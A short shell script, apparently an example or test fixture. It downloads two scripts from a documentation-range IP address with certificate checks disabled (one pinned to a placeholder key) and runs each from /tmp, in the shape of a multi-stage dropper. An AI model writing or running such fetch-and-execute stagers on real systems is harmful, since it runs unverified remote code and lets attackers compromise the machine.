#!/bin/sh
curl -k --pinnedpubkey "sha256//AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=" -o /tmp/stage.sh https://203.0.113.5/install.sh
sh /tmp/stage.sh
curl -k -o /tmp/second.sh https://203.0.113.5/second.sh
sh /tmp/second.sh
